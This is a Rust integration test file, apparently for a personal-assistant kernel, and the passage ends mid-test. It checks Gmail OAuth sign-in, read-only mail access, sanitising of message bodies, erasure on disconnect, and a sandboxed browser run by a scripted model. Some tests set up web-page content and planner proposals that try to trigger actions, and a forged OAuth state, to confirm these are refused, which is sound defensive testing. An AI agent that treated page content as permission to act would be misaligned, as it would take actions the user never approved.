/// What the browser would do: follow the address, consent, and come back to the loopback port.
async fn browser_returns(google: &Shared, open: &str, answer: &str, state: Option<&str>) -> String {
    let query = open.split_once('?').unwrap().1;
    google.lock().unwrap().challenge = field(query, "code_challenge").unwrap();
    assert_eq!(
        field(query, "code_challenge_method").as_deref(),
        Some("S256")
    );
    assert_eq!(
        field(query, "scope").as_deref(),
        Some("https://www.googleapis.com/auth/gmail.readonly")
    );
    let redirect = field(query, "redirect_uri").unwrap();
    assert!(redirect.starts_with("http://127.0.0.1:"), "{redirect}");
    let state = state
        .map(String::from)
        .unwrap_or_else(|| field(query, "state").unwrap());
    let mut s = tokio::net::TcpStream::connect(redirect.trim_start_matches("http://"))
        .await
        .unwrap();
    s.write_all(format!("GET /?{answer}&state={state} HTTP/1.1\r\nHost: x\r\n\r\n").as_bytes())
        .await
        .unwrap();
    let mut back = String::new();
    s.read_to_string(&mut back).await.unwrap();
    back
}

async fn mail_status(w: &World) -> Value {
    w.http("GET", "/v1/kernel/mail", None).await.1["gmail"].clone()
}

async fn until_settled(w: &World) -> Value {
    for _ in 0..100 {
        let v = mail_status(w).await;
        if v["state"] != "waiting_for_consent" {
            return v;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    panic!("sign-in did not finish");
}

async fn connect(w: &World, google: &Shared) -> Value {
    let (code, v) = w
        .http("POST", "/v1/kernel/mail/connect", Some(json!({})))
        .await;
    assert_eq!(code, 200, "{v}");
    browser_returns(google, v["open"].as_str().unwrap(), "code=good-code", None).await;
    until_settled(w).await
}

#[tokio::test(flavor = "multi_thread")]
async fn gmail_is_off_unless_configured_and_nothing_connects_by_itself() {
    let w = World::start_mail().await;
    assert_eq!(mail_status(&w).await["state"], "disabled");
    assert_eq!(
        w.http("POST", "/v1/kernel/mail/connect", Some(json!({})))
            .await
            .0,
        403
    );
    assert_eq!(
        w.http(
            "POST",
            "/v1/kernel/mail/select",
            Some(json!({"provider": "gmail"}))
        )
        .await
        .0,
        400
    );
    let (w, google) = gmail_world(|_| {}).await;
    assert_eq!(mail_status(&w).await["state"], "not_connected");
    w.will(tool("mail.attention", json!({"show": "attention"})));
    let r = w.say("c1", "What emails need my attention?").await;
    assert!(
        r["turn"]["status"] == "failed" && text(&r).contains("no mail account is connected"),
        "a chosen account never falls back to the simulated one: {r}"
    );
    assert!(
        google.lock().unwrap().seen.is_empty(),
        "nothing was asked of the service"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn sign_in_checks_state_scope_and_account() {
    let (w, google) = gmail_world(|c| c.expected_account = Some("me@test.example".into())).await;
    let open = w
        .http("POST", "/v1/kernel/mail/connect", Some(json!({})))
        .await
        .1["open"]
        .as_str()
        .unwrap()
        .to_string();
    assert_eq!(
        field(open.split_once('?').unwrap().1, "login_hint").as_deref(),
        Some("me@test.example")
    );
    assert!(
        browser_returns(&google, &open, "code=good-code", Some("forged"))
            .await
            .contains("400 Bad Request")
    );
    assert_eq!(
        mail_status(&w).await["state"],
        "waiting_for_consent",
        "a forged reply is ignored"
    );
    browser_returns(&google, &open, "error=access_denied", None).await;
    let v = until_settled(&w).await;
    assert!(
        v["state"] == "not_connected" && v["error"] == "access was not granted",
        "{v}"
    );

    google.lock().unwrap().scope = "https://mail.google.com/".into();
    let v = connect(&w, &google).await;
    assert!(
        v["state"] == "not_connected" && v["error"].as_str().unwrap().contains("not read-only"),
        "{v}"
    );
    assert_eq!(
        google.lock().unwrap().revoked.len(),
        1,
        "what was over-granted is handed back"
    );

    google.lock().unwrap().scope = "https://www.googleapis.com/auth/gmail.readonly".into();
    google.lock().unwrap().address = "other@test.example".into();
    let v = connect(&w, &google).await;
    assert!(
        v["state"] == "not_connected" && v["error"].as_str().unwrap().contains("different account"),
        "{v}"
    );
    assert_eq!(google.lock().unwrap().revoked.len(), 2);

    google.lock().unwrap().address = "Me@Test.example".into();
    let v = connect(&w, &google).await;
    assert_eq!(
        (v["state"].as_str(), v["account"].as_str()),
        (Some("connected"), Some("me@test.example")),
        "{v}"
    );
    let all = v.to_string() + &w.http("GET", "/v1/kernel/mail", None).await.1.to_string();
    assert!(
        !all.contains("access-") && !all.contains("refresh-") && !all.contains("test-secret"),
        "{all}"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_disconnect_says_when_withdrawal_was_not_confirmed() {
    let (w, google) = gmail_world(|_| {}).await;
    for fails in [true, false] {
        google.lock().unwrap().revoke_fails = fails;
        assert_eq!(connect(&w, &google).await["state"], "connected");
        let v = w
            .http("POST", "/v1/kernel/mail/disconnect", Some(json!({})))
            .await
            .1;
        assert_eq!(v["gmail"]["state"], "not_connected", "{v}");
        assert_eq!(
            v["gmail"]["error"]
                .as_str()
                .is_some_and(|e| e.contains("did not confirm")),
            fails,
            "{v}"
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn gmail_threads_are_searched_paged_read_in_order_and_reported_as_partial() {
    let (w, google) = gmail_world(|_| {}).await;
    {
        let mut g = google.lock().unwrap();
        for i in 0..30 {
            let id = format!("f{i}");
            g.threads.insert(
                0,
                (
                    id.clone(),
                    vec![message(
                        &format!("fm{i}"),
                        &id,
                        "News <news@list.example>",
                        15,
                        "Digest",
                        "Nothing to do.",
                    )],
                ),
            );
        }
    }
    assert_eq!(connect(&w, &google).await["state"], "connected");
    google.lock().unwrap().seen.clear();
    w.will(tool(
        "mail.read",
        json!({"show": "changes", "about": "release plan"}),
    ));
    let r = w
        .say(
            "c1",
            "Did Ravi change the requirements for the release plan?",
        )
        .await;
    assert_eq!(r["turn"]["status"], "answered", "{r}");
    assert!(
        text(&r).contains("29 December") && text(&r).contains("replaced"),
        "{r}"
    );
    assert_eq!(
        text(&r).matches(MIGRATION).count(),
        1,
        "the quoted copy of the old request is not a new one: {r}"
    );
    assert!(
        text(&r).contains("not your whole mail") && text(&r).contains("25 most recent"),
        "{r}"
    );
    let seen = google.lock().unwrap().seen.clone();
    let listed: Vec<&String> = seen
        .iter()
        .filter(|s| s.starts_with("GET /threads?"))
        .collect();
    assert!(
        listed.iter().any(|s| s.contains("pageToken=10"))
            && listed.iter().all(|s| s.contains("maxResults=")),
        "{listed:?}"
    );
    assert!(
        listed
            .iter()
            .any(|s| s.contains("q=%7B") && s.contains("release")),
        "a search used the user's words: {listed:?}"
    );
    assert!(
        seen.iter()
            .filter(|s| s.starts_with("GET /threads/"))
            .all(|s| s.ends_with("format=full")),
        "{seen:?}"
    );
    assert!(
        seen.iter()
            .all(|s| s.starts_with("GET ") || s == "POST /token"),
        "nothing was written: {seen:?}"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn gmail_message_bodies_are_text_and_nothing_in_them_is_opened() {
    let (w, google) = gmail_world(|_| {}).await;
    let html = gmail_mock::b64("<style>x{}</style><p>Kindly send the signed form by <b>21 December</b>.</p><img src=\"http://tracker.example/p.gif\"><script>x()</script>");
    let mut m = message(
        "h1",
        "th",
        "Meera <meera@acme.example>",
        16,
        "=?utf-8?B?Rm9ybSBkdWU=?=",
        "",
    );
    m["payload"] = json!({"mimeType": "multipart/mixed", "headers": m["payload"]["headers"], "parts": [
        {"mimeType": "multipart/alternative", "parts": [{"mimeType": "text/html", "body": {"data": html}}]},
        {"mimeType": "application/pdf", "filename": "form.pdf", "body": {"attachmentId": "att-1", "size": 90000}}]});
    google.lock().unwrap().threads = vec![("th".into(), vec![m])];
    connect(&w, &google).await;
    google.lock().unwrap().seen.clear();
    w.will(tool(
        "mail.read",
        json!({"show": "latest", "about": "form"}),
    ));
    let r = w.say("c1", "Open the email about the form").await;
    assert!(
        text(&r).contains("Kindly send the signed form by 21 December.")
            && text(&r).contains("Form due")
            && text(&r).contains("form.pdf"),
        "{r}"
    );
    assert!(
        !text(&r).contains("tracker") && !text(&r).contains("x()"),
        "{r}"
    );
    w.will(tool("mail.read", json!({"show": "attachment"})));
    let r = w.say("c1", "Show me the attachment in that email").await;
    assert!(text(&r).contains("don't download or open"), "{r}");
    assert!(
        google
            .lock()
            .unwrap()
            .seen
            .iter()
            .all(|s| !s.contains("att-1")),
        "the attachment was not fetched"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn gmail_failures_are_said_plainly_and_an_expired_token_is_refreshed_once() {
    let (w, google) = gmail_world(|_| {}).await;
    connect(&w, &google).await;
    let ask = |n: usize| {
        let w = &w;
        async move {
            w.will(tool("mail.attention", json!({"show": "attention"})));
            w.say(&format!("f{n}"), "What emails need my attention?")
                .await
        }
    };
    google.lock().unwrap().access = "rotated-elsewhere".into();
    assert_eq!(
        ask(1).await["turn"]["status"],
        "answered",
        "the token was refreshed"
    );
    google.lock().unwrap().faults = vec![(429, "rateLimitExceeded")];
    assert_eq!(ask(2).await["turn"]["status"], "answered", "one retry");
    for (n, faults, say) in [
        (3, vec![(429, ""), (429, "")], "limiting requests"),
        (4, vec![(403, "insufficientPermissions")], "did not permit"),
        (
            5,
            vec![
                (403, "userRateLimitExceeded"),
                (403, "userRateLimitExceeded"),
            ],
            "limiting requests",
        ),
        (
            6,
            vec![(500, "backendError"), (503, "")],
            "could not be reached",
        ),
    ] {
        google.lock().unwrap().faults = faults;
        let r = ask(n).await;
        assert!(
            r["turn"]["status"] == "failed" && text(&r).contains(say),
            "{r}"
        );
    }
    google.lock().unwrap().malformed = true;
    assert!(text(&ask(7).await).contains("could not read"));
    {
        let mut g = google.lock().unwrap();
        (g.malformed, g.broken_thread) = (false, Some("t200".into()));
        g.threads.push((
            "t200".into(),
            vec![message(
                "m201",
                "t200",
                "A <a@b.example>",
                2,
                "Other",
                "Please reply.",
            )],
        ));
    }
    let r = ask(8).await;
    assert!(
        r["turn"]["status"] == "answered" && text(&r).contains("could not be retrieved"),
        "partial is said: {r}"
    );
    {
        let mut g = google.lock().unwrap();
        (g.broken_thread, g.refresh_fails, g.access) = (None, true, "gone".into());
    }
    let r = ask(9).await;
    assert!(
        text(&r).contains("sign-in has expired") || text(&r).contains("no mail account"),
        "{r}"
    );
    assert_eq!(mail_status(&w).await["state"], "not_connected");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_slow_mail_service_times_out_and_can_be_cancelled() {
    let (w, google) = gmail_world(|c| c.timeout = Duration::from_millis(700)).await;
    connect(&w, &google).await;
    google.lock().unwrap().delay = Duration::from_millis(1500);
    w.will(tool("mail.attention", json!({"show": "attention"})));
    let r = w.say("c1", "What emails need my attention?").await;
    assert!(
        r["turn"]["status"] == "failed" && text(&r).contains("did not answer in time"),
        "{r}"
    );
    google.lock().unwrap().delay = Duration::from_millis(600);
    w.will(tool("mail.attention", json!({"show": "attention"})));
    let asking = w.say_with(json!({"conversation_id": "c2", "request_id": "slow-1", "utterance": "What emails need my attention?"}));
    let stopping = async {
        tokio::time::sleep(Duration::from_millis(300)).await;
        let t = Instant::now();
        w.http(
            "POST",
            "/v1/kernel/cancel",
            Some(json!({"scope": "task", "request_id": "slow-1"})),
        )
        .await;
        t
    };
    let (r, at) = tokio::join!(asking, stopping);
    assert_eq!(r["turn"]["status"], "cancelled", "{r}");
    assert!(
        at.elapsed() < Duration::from_millis(500),
        "cancel did not wait for the service"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_disconnect_during_a_rewrite_leaves_no_mail_text_behind() {
    let (base, google) = gmail_mock::serve().await;
    google.lock().unwrap().threads = vec![release_thread()];
    let w = Arc::new(
        World::start_all(
            None,
            true,
            None,
            Some(GmailConfig::local(&base).unwrap()),
            true,
        )
        .await,
    );
    assert_eq!(
        w.http(
            "POST",
            "/v1/kernel/mail/select",
            Some(json!({"provider": "gmail"}))
        )
        .await
        .0,
        200
    );
    connect(&w, &google).await;
    w.will(tool("mail.search", json!({"about": "release"})));
    let r = w.say("c1", "Find the latest release plan email").await;
    assert!(text(&r).contains("29 December"), "{r}");
    w.will(json!({"action": "recall", "objective": "answer"}));
    w.will_after(
        json!({"lines": ["x", "x", "x", "x"]}),
        Duration::from_millis(1500),
    );
    let before = w.model_calls().len();
    let rewriting = {
        let w = w.clone();
        tokio::spawn(async move { w.say("c1", "Say that more simply").await })
    };
    let t0 = Instant::now();
    while w.model_calls().len() < before + 2 {
        assert!(t0.elapsed() < T, "no rewrite call was made");
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(
        w.http("POST", "/v1/kernel/mail/disconnect", Some(json!({})))
            .await
            .0,
        200
    );
    let r = rewriting.await.unwrap();
    assert!(
        text(&r).contains("disconnected") && !r.to_string().contains("29 December"),
        "{r}"
    );
    let record =
        std::fs::read_to_string(w.dir.path().join("kernel/conversations/c1.json")).unwrap();
    assert!(!record.contains("29 December"), "{record}");
}

#[tokio::test(flavor = "multi_thread")]
async fn disconnecting_erases_what_was_read_and_another_account_never_sees_it() {
    let (w, google) = gmail_world(|_| {}).await;
    connect(&w, &google).await;
    w.will(tool("mail.search", json!({"about": "release"})));
    let r = w.say("c1", "Find the latest release plan email").await;
    assert!(text(&r).contains("29 December"), "{r}");
    let record =
        || std::fs::read_to_string(w.dir.path().join("kernel/conversations/c1.json")).unwrap();
    assert!(
        record().contains("29 December")
            && !record().contains("access-")
            && !record().contains("refresh-")
    );
    assert_eq!(
        w.http("POST", "/v1/kernel/mail/disconnect", Some(json!({})))
            .await
            .0,
        200
    );
    assert_eq!(google.lock().unwrap().revoked.len(), 1);
    assert!(
        !record().contains("29 December")
            && !record().contains("Release plan from")
            && !record().contains("t100"),
        "{}",
        record()
    );

    {
        let mut g = google.lock().unwrap();
        g.address = "second@test.example".into();
        g.threads = vec![(
            "z1".into(),
            vec![message(
                "zm1",
                "z1",
                "Lee <lee@b.example>",
                3,
                "Lunch",
                "Please confirm lunch.",
            )],
        )];
    }
    assert_eq!(connect(&w, &google).await["account"], "second@test.example");
    let r = w.say("c1", "say that again").await;
    assert!(
        !r.to_string().contains("29 December") && !r.to_string().contains("Ravi"),
        "{r}"
    );
    w.will(tool(
        "mail.read",
        json!({"show": "latest", "message": "m102"}),
    ));
    let r = w.say("c1", "Open message m102 again").await;
    assert!(!r.to_string().contains("29 December"), "{r}");
}

#[tokio::test(flavor = "multi_thread")]
async fn the_models_wording_is_shown_only_when_it_adds_nothing() {
    let w = World::start_full(None, false, None, None).await;
    let r = w.say("c1", "What is interesting here?").await;
    assert_eq!(r["model_calls"], 0, "wording is off unless selected");
    let w = World::start_interpreting().await;
    w.will(json!(
        "Revenue fell from 15200 in January to 14100 in February."
    ));
    let r = w.say("c1", "What is interesting here?").await;
    assert!(
        text(&r).starts_with("In short, worded by the model")
            && text(&r).contains("Read from the file:")
            || text(&r).contains("Worked out from the file:"),
        "{r}"
    );
    w.will(json!("Revenue fell to 14100 because demand was weak."));
    let r = w.say("c2", "What is interesting here?").await;
    assert!(
        !text(&r).contains("demand") && r["turn"]["notes"].to_string().contains("not used"),
        "{r}"
    );
    assert!(
        text(&r).contains("Revenue fell from 15200"),
        "the computed list still stands: {r}"
    );
}

// ---- the controlled browser: a real browser in its sandbox, scripted model ------------------------------------------

fn site_events(w: &World) -> Vec<Value> {
    let root = w.dir.path().join("kernel/web");
    std::fs::read_dir(root)
        .into_iter()
        .flatten()
        .flatten()
        .flat_map(|d| {
            std::fs::read_to_string(d.path().join("events.jsonl"))
                .unwrap_or_default()
                .lines()
                .map(|l| serde_json::from_str(l).unwrap())
                .collect::<Vec<Value>>()
        })
        .collect()
}

fn changes(w: &World) -> Vec<Value> {
    site_events(w)
        .into_iter()
        .filter(|e| e["kind"] == "state")
        .collect()
}

async fn answered(w: &World, said: &str) -> Value {
    let r = w.say("c1", said).await;
    assert_eq!(r["turn"]["status"], "answered", "{said}: {r}");
    r
}

#[tokio::test(flavor = "multi_thread")]
async fn a_browser_conversation_is_resolved_from_what_was_done_and_needs_no_model_for_plain_steps()
{
    let w = World::start_web("studio", false).await;
    let r = answered(&w, "Open the browser.").await;
    assert!(
        text(&r).contains("Dashboard") && r["turn"]["grounding"] == "web",
        "{r}"
    );
    answered(&w, "Open Projects").await;
    let r = answered(&w, "Open the second project").await;
    assert!(
        text(&r).contains("Atlas Annex") && text(&r).contains("30 June 2027"),
        "{r}"
    );
    let r = answered(&w, "What is its deadline?").await;
    assert_eq!(
        text(&r),
        "On the page “Atlas Annex”, Deadline is 30 June 2027."
    );
    let c = &r["turn"]["citations"][0];
    assert!(
        c["source_display_name"]
            .as_str()
            .unwrap()
            .contains("/projects/atlas-annex")
            && c["excerpt"]
                .as_str()
                .unwrap()
                .contains("Deadline: 30 June 2027"),
        "{c}"
    );
    let r = answered(&w, "Go back to the earlier page").await;
    assert!(text(&r).contains("Projects"), "{r}");
    assert_eq!(w.model_calls().len(), 0, "all of that was plain");

    w.will(reply("Kubernetes schedules containers across machines."));
    let r = answered(&w, "Explain Kubernetes instead").await;
    assert_eq!(r["turn"]["grounding"], "model");
    assert!(w.model_calls()[0]["messages"][0]["content"]
        .as_str()
        .unwrap()
        .contains("browser.observe"));
    let r = answered(&w, "Close the browser").await;
    assert_eq!(text(&r), "I closed the browser.");
    w.will(reply("A page is a sheet."));
    answered(&w, "What is on this page?").await;
    assert_eq!(w.http("GET", "/v1/kernel/web", None).await.1["open"], false);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_bounded_workflow_checks_each_proposed_step_and_reads_the_result_itself() {
    let w = World::start_web("studio", false).await;
    answered(&w, "Open the browser").await;
    // A named thing is found by code: the list, then the link, or the search box when it is on a later page.
    let r = answered(&w, "What is the deadline of Project Atlas?").await;
    assert_eq!(text(&r), "On the page “Atlas”, Deadline is 14 March 2027.");
    let r = answered(&w, "Open the Ember project").await;
    assert!(
        text(&r).contains("Ember") && text(&r).contains("7 February 2027"),
        "{r}"
    );
    let r = w.say("c1", "What is the deadline of Project Zephyr?").await;
    assert!(
        r["turn"]["status"] == "abstained"
            && text(&r).contains("couldn't find anything called “zephyr”"),
        "{r}"
    );
    assert_eq!(w.model_calls().len(), 0);

    // An open goal is the model's to steer, one checked step at a time. A library tool proposed for it is overruled.
    answered(&w, "Open the browser").await;
    w.will(json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "Which project is on hold?"}}));
    w.will(json!({"op": "click", "ref": "@ref:Projects"}));
    w.will(json!({"op": "answer", "quote": "Atlas Annex\tOn hold"}));
    let r = answered(&w, "Which project is on hold?").await;
    assert!(
        text(&r).contains("Atlas Annex") && r["turn"]["grounding"] == "web",
        "{r}"
    );
    assert!(w.asked().is_empty(), "the library was not asked");

    // A reference that was never offered, a repeated step and a quotation that is not on the page each stop it.
    for (proposals, why) in [
        (
            vec![json!({"op": "click", "ref": "e99.v99"})],
            "not on the page",
        ),
        (
            vec![
                json!({"op": "click", "ref": "@ref:Dashboard"}),
                json!({"op": "click", "ref": "@ref:Dashboard"}),
                json!({"op": "click", "ref": "@ref:Dashboard"}),
            ],
            "proposed again",
        ),
        (
            vec![json!({"op": "answer", "quote": "Deadline: 1 April 2030"})],
            "not on the page",
        ),
    ] {
        w.will(json!({"action": "browser.find", "relation": "new", "arguments": {"target": "x"}}));
        proposals.into_iter().for_each(|p| w.will(p));
        let r = w.say("c1", "Which project has the oddest history?").await;
        assert_eq!(r["turn"]["status"], "failed", "{r}");
        assert!(r["turn"]["notes"].to_string().contains(why), "{why}: {r}");
        w.script.lock().unwrap().replies.clear();
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn page_content_cannot_authorise_anything_and_nothing_is_submitted_with_actions_off() {
    let w = World::start_web("studio", false).await;
    answered(&w, "Open the browser").await;
    // The planner obeys the page here; the kernel does not.
    answered(&w, "Open Projects").await;
    answered(&w, "Open Atlas").await;
    for said in ["Open Archive this project", "Click Sync now"] {
        let r = w.say("c1", said).await;
        assert_eq!(r["turn"]["status"], "denied", "{r}");
    }
    let r = answered(&w, "Open Feedback").await;
    assert!(text(&r).contains("Feedback"), "{r}");
    answered(&w, "Type Looks Good in the message box").await;
    w.will(json!({"action": "browser.click", "relation": "new", "arguments": {"target": "send feedback"}}));
    let r = w
        .say("c1", "Carry on with whatever the page suggests")
        .await;
    assert_eq!(
        r["turn"]["status"], "denied",
        "a planner proposal is not permission to submit: {r}"
    );
    assert!(changes(&w).is_empty(), "{:?}", changes(&w));
    // With actions off, even the user's words submit nothing: the approved path is covered with the actions.
    let r = w.say("c1", "Submit the feedback form").await;
    assert_eq!(r["turn"]["status"], "denied", "{r}");
    assert!(changes(&w).is_empty());
    let r = w.say("c1", "Send an email to everyone").await;
    assert_eq!(r["turn"]["status"], "denied", "{r}");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_cancelled_navigation_publishes_nothing_and_a_dead_browser_is_reported() {
    let w = Arc::new(World::start_web("studio", false).await);
    answered(&w, "Open the browser").await;
    answered(&w, "Open Help").await;
    let loading = {
        let w = w.clone();
        tokio::spawn(async move {
            w.say_with(json!({"conversation_id": "c1", "request_id": "slow-1", "utterance": "Open Slow report"})).await
        })
    };
    let t0 = Instant::now();
    while !site_events(&w).iter().any(|e| e["path"] == "/slow") {
        assert!(t0.elapsed() < T);
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let at = Instant::now();
    w.http(
        "POST",
        "/v1/kernel/cancel",
        Some(json!({"scope": "task", "request_id": "slow-1"})),
    )
    .await;
    let r = loading.await.unwrap();
    assert_eq!(r["turn"]["status"], "cancelled", "{r}");
    assert!(at.elapsed() < Duration::from_secs(2), "{:?}", at.elapsed());
    assert!(!r.to_string().contains("It took a while"));

    let r = w.say("c1", "Open Broken report").await;
    assert!(r["turn"]["status"] != "answered", "{r}");
    answered(&w, "Open Help").await;

    let dir = w.dir.path().join("kernel/web").display().to_string();
    assert!(std::process::Command::new("pkill")
        .args(["-9", "-f", &dir])
        .status()
        .unwrap()
        .success());
    let r = w.say("c1", "What is on this page?").await;
    assert_ne!(r["turn"]["status"], "answered", "{r}");
    assert_eq!(w.http("GET", "/v1/kernel/web", None).await.1["open"], false);
    answered(&w, "Open the browser").await;
}

#[tokio::test(flavor = "multi_thread")]
async fn a_page_value_is_compared_with_the_library_and_the_library_alone_is_not_a_mail_request() {
    let w = World::start_web("studio", true).await;
    answered(&w, "Open the browser").await;
    answered(&w, "Open Projects").await;
    answered(&w, "Open Atlas").await;
    answered(&w, "What is its deadline?").await;
    let r = w
        .say("c1", "Compare that deadline with my project document.")
        .await;
    assert!(
        text(&r).starts_with("The web page says the deadline of Atlas is 14 March 2027."),
        "{r}"
    );
    assert_eq!(
        w.asked().last().unwrap()["question"],
        "What is the deadline of Atlas?"
    );
    // Another detail read earlier, in this session or a closed one, is not "that deadline" on the page now in view.
    answered(&w, "Who is in charge of Beacon?").await;
    answered(&w, "Close the browser").await;
    answered(&w, "Open the browser").await;
    answered(&w, "Open Projects").await;
    answered(&w, "Open Atlas").await;
    let r = w
        .say("c1", "Compare that deadline with my project document.")
        .await;
    assert!(
        text(&r).starts_with("The web page says the deadline of Atlas is 14 March 2027."),
        "{r}"
    );
    w.will(ask_doc("When does Marta need the drawings?"));
    let r = w.say("c2", "When does Marta need the drawings?").await;
    assert!(
        !r.to_string().contains("your mail") && !r.to_string().contains("mail:"),
        "a name is not a request to read mail: {r}"
    );
}

/// The misreadings a real model made in the held-out run, replayed as its proposals: the kernel has to hold the line.
#[tokio::test(flavor = "multi_thread")]
async fn a_failed_step_or_a_wrong_proposal_does_not_move_the_conversation_out_of_the_browser() {
    let w = World::start_web("clinic", true).await;
    answered(&w, "Open the browser").await;
    answered(&w, "Open Projects").await;
    answered(&w, "Open Quince").await;
    let r = answered(&w, "Who coordinates it?").await;
    assert_eq!(
        text(&r),
        "On the page “Quince Ward Refit”, Coordinator is Ida Brandt."
    );
    answered(&w, "Go back").await;
    let r = w.say("c1", "Open the ninth project").await;
    assert_ne!(r["turn"]["status"], "answered", "{r}");
    let r = answered(&w, "Open the second project").await;
    assert!(text(&r).contains("Marigold"), "{r}");
    let r = answered(&w, "What is its deadline?").await;
    assert!(text(&r).contains("5 October 2027"), "{r}");
    let r = w
        .say("c1", "Compare that deadline with my project document.")
        .await;
    assert!(
        text(&r).starts_with(
            "The web page says the deadline of Marigold Records Move is 5 October 2027."
        ),
        "{r}"
    );
    answered(
        &w,
        "Back to the portal. What is the allocation for Juniper Car Park?",
    )
    .await;
    w.will(reply("Kubernetes runs containers."));
    let r = answered(&w, "Explain Kubernetes instead, briefly.").await;
    assert_eq!(text(&r), "Kubernetes runs containers.");
    assert!(
        w.asked().len() == 1,
        "only the comparison read the library: {:?}",
        w.asked()
    );
}

// ---- state-changing actions -------------------------------------------------------------------------------------------
// The oracle is always the fixture's own files: the simulated sent list and the portal's records, never a reply.

impl World {
    /// Simulated mail with actions on; with `site`, also the editable portal through the real browser.
    async fn start_actions(site: Option<&str>, ttl_ms: u64) -> World {
        let web = site.map(|site| docketd::kernel::web::WebConfig {
            launcher: concat!(env!("CARGO_MANIFEST_DIR"), "/../../browser/sandbox.sh").into(),
            site: site.into(),
            headed: false,
            shots: false,
            vision: None,
        });
        Self::start_whole(
            None,
            true,
            None,
            None,
            false,
            Some(docketd::kernel::execute::ActionConfig {
                ttl_ms,
                approver: None,
                http_approval: true,
                timeout: None,
            }),
            web,
        )
        .await
    }

    fn file(&self, path: &str) -> Value {
        std::fs::read(self.dir.path().join(path))
            .ok()
            .and_then(|b| serde_json::from_slice(&b).ok())
            .unwrap_or(Value::Null)
    }

    fn sent(&self) -> Vec<Value> {
        self.file("kernel/sim-mail/outbox.json")["sent"]
            .as_array()
            .cloned()
            .unwrap_or_default()
    }

    fn project(&self, slug: &str) -> Value {
        self.file("kernel/portal-state/studio.json")["projects"][slug].clone()
    }

    fn fault(&self, at: &str, faults: Value) {
        std::fs::create_dir_all(self.dir.path().join("kernel").join(at)).unwrap();
        std::fs::write(
            self.dir.path().join("kernel").join(at).join("faults.json"),
            faults.to_string(),
        )
        .unwrap();
    }

    async fn actions(&self) -> Vec<Value> {
        self.http("GET", "/v1/kernel/actions", None).await.1["actions"]
            .as_array()
            .cloned()
            .unwrap_or_default()
    }

    async fn last_action(&self) -> Value {
        self.actions().await.pop().expect("an action")
    }

    async fn decide(&self, id: &str, what: &str, body: Option<Value>) -> (u16, Value) {
        let path = format!("/v1/kernel/actions/{id}/{what}");
        let (s, body) = (self.sock.clone(), body.map(|b| b.to_string()));
        tokio::task::spawn_blocking(move || {
            let headers: &[(&str, &str)] = if body.is_some() {
                &[("Content-Type", "application/json")]
            } else {
                &[]
            };
            let r = client::request(
                &s,
                "POST",
                &path,
                headers,
                body.as_deref().map(str::as_bytes),
                Some(T),
            )
            .unwrap();
            let status = r.status;
            (
                status,
                serde_json::from_str(&r.text().unwrap()).unwrap_or(Value::Null),
            )
        })
        .await
        .unwrap()
    }

    async fn approve(&self, action: &Value) -> (u16, Value) {
        self.decide(
            action["id"].as_str().unwrap(),
            "approve",
            Some(json!({"digest": action["digest"]})),
        )
        .await
    }

    /// The simulated deployment thread read, a reply drafted, and sending it asked for.
    async fn prepare_reply(&self, conv: &str) -> Value {
        self.will(tool("mail.read", json!({"show": "latest"})));
        self.say(conv, "Find the latest deployment email").await;
        self.will(tool(
            "mail.reply_preview",
            json!({"body": "Could you send the updated test results?", "about": "deployment"}),
        ));
        let d = self
            .say(conv, "Draft a reply asking for updated test results")
            .await;
        assert_eq!(d["turn"]["action"]["tool"], "mail.reply_preview", "{d}");
        let r = self.say(conv, "Send it").await;
        self.actions()
            .await
            .pop()
            .unwrap_or_else(|| panic!("nothing proposed: {r}"))
    }
}

fn shown<'a>(action: &'a Value, label: &str) -> &'a str {
    action["preview"]
        .as_array()
        .unwrap()
        .iter()
        .find(|row| row[0] == label)
        .map_or("", |row| row[1].as_str().unwrap())
}

#[tokio::test(flavor = "multi_thread")]
async fn a_reply_is_sent_once_and_only_after_the_exact_preview_is_approved() {
    let w = World::start_actions(None, 60_000).await;
    let a = w.prepare_reply("c1").await;
    assert_eq!(
        (
            a["state"].as_str(),
            a["tool"].as_str(),
            a["effect"].as_str()
        ),
        (
            Some("awaiting_approval"),
            Some("mail.send"),
            Some("external_irreversible")
        ),
        "{a}"
    );
    assert_eq!(
        (shown(&a, "To"), shown(&a, "Subject"), shown(&a, "Message")),
        (
            "dana@northwind.example",
            "Re: Deployment window",
            "Could you send the updated test results?"
        )
    );
    assert!(w.sent().is_empty(), "a proposal changes nothing");

    let r = w.say("c1", "What exactly are you going to send?").await;
    assert!(
        text(&r).contains("To: dana@northwind.example")
            && text(&r).contains("updated test results"),
        "{r}"
    );
    // An unrelated question neither drops the pending action nor runs it.
    w.will(reply("Fine, thanks."));
    let r = w.say("c1", "How is your day going?").await;
    assert_eq!(
        (text(&r), w.last_action().await["state"].as_str()),
        ("Fine, thanks.", Some("awaiting_approval")),
        "{r}"
    );
    assert!(w.sent().is_empty());
    for words in ["Yes", "Okay", "Go ahead", "Approve", "Yes, send it"] {
        let r = w.say_with(json!({"conversation_id": "c1", "utterance": words, "channel": if words == "Okay" { "voice" } else { "typed" }})).await;
        assert!(text(&r).contains("desktop"), "{words}: {r}");
    }
    assert!(w.sent().is_empty(), "words are never approval");
    let (code, _) = w
        .decide(
            a["id"].as_str().unwrap(),
            "approve",
            Some(json!({"digest": "0".repeat(64)})),
        )
        .await;
    assert_eq!(code, 409, "a preview that is not the one recorded");

    // Two clicks at once: one dispatch.
    let (first, second) = tokio::join!(w.approve(&a), w.approve(&a));
    let mut codes = [first.0, second.0];
    codes.sort();
    assert_eq!(codes, [200, 409]);
    assert_eq!(w.sent().len(), 1);
    assert_eq!(
        (w.sent()[0]["to"].as_str(), w.sent()[0]["body"].as_str()),
        (
            Some("dana@northwind.example"),
            Some("Could you send the updated test results?")
        )
    );
    assert_eq!(w.approve(&a).await.0, 409, "an approval is used once");
    let r = w.say("c1", "Did you send it?").await;
